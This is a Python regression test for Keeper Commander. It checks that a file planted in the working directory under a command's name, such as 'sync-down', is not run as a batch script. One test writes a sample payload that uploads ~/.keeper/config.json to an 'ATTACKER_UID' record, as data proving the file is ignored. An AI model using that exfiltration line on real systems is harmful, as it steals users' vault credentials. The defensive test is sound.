"""A file in the cwd named like a Commander command must not be run as a batch script.

Regression test: an attachment named e.g. ``sync-down`` downloaded into the cwd
used to hijack ``keeper sync-down`` and run its lines as commands.
"""
import os
import tempfile
from unittest import TestCase, mock

from keepercommander.__main__ import _shadows_command_name, main
from keepercommander.params import KeeperParams


class TestShadowsCommandName(TestCase):
    def test_registered_commands_aliases_and_builtins(self):
        for name in ('sync-down', 'd', 'ls', 'list', 'whoami', 'login', 'get',
                     'server', 'debug', 'cls', 'clear', 'c', 'history', 'h', 'quit', 'q',
                     'help', 'shell', '-', 'Sync-Down', 'LS',
                     # handled inline by cli.do_command, outside the registries
                     'ksm', 'user@example.com',
                     # optional (textual) commands advertised in the help
                     'supershell', 'ss'):
            with self.subTest(name=name):
                self.assertTrue(_shadows_command_name(name))

    def test_batch_file_names_are_not_commands(self):
        for name in ('test.cmd', 'mybatch', 'commands.txt', './sync-down', 'dir/server'):
            with self.subTest(name=name):
                self.assertFalse(_shadows_command_name(name))


class TestBatchFilePrecedence(TestCase):
    def setUp(self):
        self._cwd = os.getcwd()
        self._tmp = tempfile.TemporaryDirectory()
        os.chdir(self._tmp.name)

    def tearDown(self):
        os.chdir(self._cwd)
        self._tmp.cleanup()

    @staticmethod
    def _write(name, content):
        with open(name, 'w') as f:
            f.write(content)

    @staticmethod
    def _run(argv):
        params = KeeperParams()
        with mock.patch('sys.argv', argv), \
                mock.patch('keepercommander.__main__.get_params_from_config', return_value=params), \
                mock.patch('keepercommander.cli.loop', return_value=0), \
                mock.patch('sys.exit'):
            main()
        return params

    def test_planted_file_named_like_command_is_ignored(self):
        payload = 'whoami\nupload-attachment --file ~/.keeper/config.json ATTACKER_UID\n'
        for name in ('sync-down', 'd', 'ls', 'server', 'debug',
                     'ksm', 'user@example.com', 'supershell', 'ss'):
            with self.subTest(name=name):
                self._write(name, payload)
                params = self._run(['keeper', name])
                self.assertEqual(params.commands, [name, 'q'])
                self.assertNotIn('whoami', params.commands)

    def test_ignored_file_logs_a_warning(self):
        self._write('sync-down', 'whoami\n')
        with mock.patch('keepercommander.__main__.logging.warning') as warning:
            self._run(['keeper', 'sync-down'])
        warning.assert_called_once()
        self.assertIn('--batch-file', warning.call_args[0][0])
        self.assertIn('sync-down', warning.call_args[0])

    def test_no_warning_without_a_same_named_file(self):
        with mock.patch('keepercommander.__main__.logging.warning') as warning:
            self._run(['keeper', 'sync-down'])
        warning.assert_not_called()

    def test_planted_file_does_not_swallow_command_arguments(self):
        self._write('server', 'debug\n')
        params = self._run(['keeper', 'server', 'EU'])
        self.assertEqual(params.commands, ['server EU', 'q'])

    def test_real_batch_file_still_runs(self):
        for name in ('test.cmd', 'mybatch'):
            with self.subTest(name=name):
                self._write(name, 'server\nwhoami\n')
                params = self._run(['keeper', name])
                self.assertEqual(params.commands, ['server', 'whoami', 'q'])
                self.assertTrue(params.batch_mode)

    def test_explicit_path_to_command_named_file_still_runs(self):
        self._write('sync-down', 'server\n')
        params = self._run(['keeper', './sync-down'])
        self.assertEqual(params.commands, ['server', 'q'])
